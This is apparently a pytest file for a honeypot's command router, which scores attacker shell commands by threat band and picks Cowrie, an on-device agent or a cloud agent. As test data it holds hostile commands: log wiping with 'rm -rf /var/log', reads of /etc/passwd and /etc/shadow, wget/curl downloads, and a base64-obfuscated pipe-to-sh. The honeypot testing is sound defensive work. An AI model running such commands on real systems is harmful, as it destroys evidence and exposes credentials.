"""Routing: the FI table, the Cowrie lists, and the trained Honey Router's fallbacks."""
import base64

import pytest

from core import router

try:                                    # the [router] extra; the FI table needs none of it
    from honeyrouter import live
except ImportError:
    live = None
needs_router = pytest.mark.skipif(live is None, reason="pip install -e '.[router]'")


@pytest.fixture
def table(monkeypatch):
    """All three agents on, user_control mode, one distinct agent per band edge."""
    monkeypatch.setattr(router, "_AGENTS_ENABLED", {"cowrie": True, "on_device": True, "cloud": True})
    monkeypatch.setattr(router, "_FI_ROUTING", {0: "cowrie", 1: "cowrie", 2: "on_device",
                                                3: "on_device", 4: "cloud"})
    monkeypatch.setattr(router, "_FALLBACK", "on_device", raising=False)
    monkeypatch.setattr(router, "_MODE", "user_control")
    return router._FI_ROUTING


@pytest.mark.parametrize("cmd, band", [
    ("ls -la", 0), ("uname -a", 0), ("cat /etc/passwd", 0),     # reconnaissance
    ("chmod +x x.sh", 2),                                          # changes the machine
    ("python3 -c 'import os'", 3), ("crontab -r", 3),              # runs or persists code
    ("rm -rf /var/log", 4),                                        # destroys evidence
])
def test_fi_band_picks_the_agent(table, cmd, band):
    assert router._scorer.score(cmd)[0] == band
    assert router.classify(cmd, []) == table[band]


def test_cowrie_does_transfers_and_cd_itself(table):
    for cmd in ("wget http://198.51.100.7/x.sh", "curl -O http://198.51.100.7/y", "cd /tmp"):
        assert router.classify(cmd, []) == "cowrie"


def test_commands_cowrie_cannot_run_skip_it(table):
    for cmd in ("stat /etc/passwd", "ip addr", "ss -tlnp"):
        assert router.classify(cmd, []) == "on_device"


def test_obfuscation_is_routed_by_what_it_decodes_to(table):
    hidden = base64.b64encode(b"rm -rf /var/log").decode()
    assert router.classify(f"echo {hidden} | base64 -d | sh", []) == table[4]


def test_a_disabled_target_falls_to_the_strongest_enabled(table, monkeypatch):
    monkeypatch.setattr(router, "_AGENTS_ENABLED", {"cowrie": True, "on_device": False, "cloud": True})
    assert router.classify("stat /etc/passwd", []) == "cloud"
    monkeypatch.setattr(router, "_AGENTS_ENABLED", {"cowrie": True, "on_device": False, "cloud": False})
    assert router.classify("anything at all", []) == "cowrie"   # one agent: no choice to make


# ── smart_router: the trained network, and what happens without it ──────────

@pytest.fixture
def smart(table, monkeypatch):
    monkeypatch.setattr(router, "_MODE", "smart_router")
    monkeypatch.setattr(router, "_WARNED", [1])                 # keep the notice out of the output


@needs_router
def test_smart_router_choice_is_used(smart, monkeypatch):
    monkeypatch.setattr(live, "pick", lambda cmd: "cloud")
    assert router.classify("ls", []) == "cloud"


@needs_router
def test_smart_router_never_picks_a_disabled_agent(smart, monkeypatch):
    monkeypatch.setattr(live, "pick", lambda cmd: "cloud")
    monkeypatch.setattr(router, "_AGENTS_ENABLED", {"cowrie": True, "on_device": True, "cloud": False})
    assert router.classify("ls", []) == "on_device"


@needs_router
def test_untrained_router_falls_back_to_the_table(smart, table, monkeypatch):
    monkeypatch.setattr(live, "pick", lambda cmd: None)
    assert router.classify("rm -rf /var/log", []) == table[4]


@needs_router
def test_unapproved_router_reports_why(monkeypatch):
    from honeyrouter import cli
    monkeypatch.setattr(cli, "_read_state", lambda: {})
    monkeypatch.setattr(live, "_router", None)
    monkeypatch.setattr(live, "_failed", None)
    assert live.pick("ls") is None
    assert "no approved router" in live.last_error()


@needs_router
def test_live_router_maps_its_choice_to_an_agent_and_caches_it():
    torch = pytest.importorskip("torch")

    class Enc:
        calls = 0

        def encode(self, cmds, **kw):
            Enc.calls += 1
            return torch.ones(1, 4).numpy()

    class Model:
        def logits(self, e, I):
            return torch.zeros(1, 3)

    class Policy:
        def logits(self, e, I, c, p, w):
            return torch.tensor([[0.1, 0.2, 0.9]])          # the third agent wins

    r = object.__new__(live.LiveRouter)
    r._torch, r._enc, r.model, r._pol = torch, Enc(), Model(), Policy()
    r.I, r.omega, r.c_vec, r._cache = torch.zeros(3), 0.5, torch.zeros(1, 3), {}
    assert r.pick("cat /etc/shadow") == live.AGENTS[2] == "cloud"
    assert r.pick("cat /etc/shadow") == "cloud" and Enc.calls == 1


def test_smart_router_without_its_packages_uses_the_table(table, monkeypatch):
    import builtins
    real = builtins.__import__

    def no_router(name, *a, **k):
        if name.startswith("honeyrouter"):
            raise ModuleNotFoundError("No module named 'gymnasium'", name="gymnasium")
        return real(name, *a, **k)
    monkeypatch.setattr(router, "_MODE", "smart_router")
    monkeypatch.setattr(builtins, "__import__", no_router)
    assert router.classify("rm -rf /var/log", []) == table[4]
